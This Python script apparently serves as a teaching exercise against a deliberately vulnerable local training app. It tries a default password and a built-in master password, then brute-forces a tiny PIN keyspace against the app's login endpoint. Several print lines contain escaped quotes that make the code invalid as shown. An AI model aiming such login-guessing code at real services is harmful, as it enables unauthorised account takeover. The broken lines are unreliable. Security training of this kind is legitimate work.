from __future__ import annotations

import argparse
import itertools
from dataclasses import dataclass

import requests
from requests import Session


"""
Educational script exploring weak authentication behavior in the training app.

Concepts covered:
- Brute-force style attempts (very small keyspace here for demo).
- Use of weak "master password" that logs in as any user.
- Detection of successful vs failed logins using HTTP response and redirects.
"""


@dataclass
class AuthAttemptResult:
    username: str
    password: str
    succeeded: bool
    status_code: int


def attempt_login(session: Session, base_url: str, username: str, password: str) -> AuthAttemptResult:
    url = f"{base_url.rstrip('/')}/login"
    resp = session.post(
        url,
        data={"username": username, "password": password},
        allow_redirects=False,
    )
    succeeded = resp.status_code in (301, 302)
    return AuthAttemptResult(username=username, password=password, succeeded=succeeded, status_code=resp.status_code)


def brute_force_small_keyspace(session: Session, base_url: str, username: str) -> list[AuthAttemptResult]:
    """
    Very small brute-force demonstration using a numeric PIN-style password space.

    This is intentionally tiny (0000-0099) to avoid long runtimes. In real engagements, brute forcing
    without permission is illegal and unethical; always operate within written rules of engagement.
    """
    results: list[AuthAttemptResult] = []
    for pin in range(0, 100):
        pw = f"{pin:04d}"
        result = attempt_login(session, base_url, username, pw)
        results.append(result)
        if result.succeeded:
            break
    return results


def main() -> None:
    parser = argparse.ArgumentParser(description="Authentication bypass testing for the vulnerable training app.")
    parser.add_argument(
        "--base-url",
        default="http://127.0.0.1:5000",
        help="Base URL of the vulnerable app (default: http://127.0.0.1:5000)",
    )
    parser.add_argument(
        "--username",
        default="admin",
        help="Target username for auth testing (default: admin)",
    )
    args = parser.parse_args()

    session = requests.Session()

    print("[*] Attempting login with known weak default password 'admin'...")
    weak_default = attempt_login(session, args.base_url, args.username, "admin")
    print(
        f"  [user={weak_default.username!r}, pass='admin'] -> HTTP {weak_default.status_code} "
        f\"-> {'SUCCESS' if weak_default.succeeded else 'fail'}\"
    )

    print("\n[*] Attempting login with master password 'letmein' (design flaw in app)...")
    master = attempt_login(session, args.base_url, args.username, "letmein")
    print(
        f"  [user={master.username!r}, pass='letmein'] -> HTTP {master.status_code} "
        f\"-> {'SUCCESS' if master.succeeded else 'fail'}\"
    )

    print("\n[*] Demonstrating very small brute-force keyspace on username 'alice' with PIN-style passwords...")
    bf_session = requests.Session()
    attempts = brute_force_small_keyspace(bf_session, args.base_url, username="alice")
    success = next((a for a in attempts if a.succeeded), None)
    for a in itertools.islice(attempts, 0, 10):
        print(
            f"  [alice/{a.password}] -> HTTP {a.status_code} -> "
            f\"{'SUCCESS' if a.succeeded else 'fail'}\"
        )
    if success:
        print(
            f"\n  -> Found working credential in small keyspace: alice/{success.password} "
            "(training example; real users should use strong unique passwords)."
        )
    else:
        print("\n  -> No valid credential found in small [0000-0099] keyspace (expected in this demo).")

    print(
        "\n[NOTE] Real-world auth testing should also consider lockout policies, MFA, session management, and "
        "credential stuffing protections. This script focuses narrowly on weak-password and master-password flaws."
    )


if __name__ == "__main__":
    main()

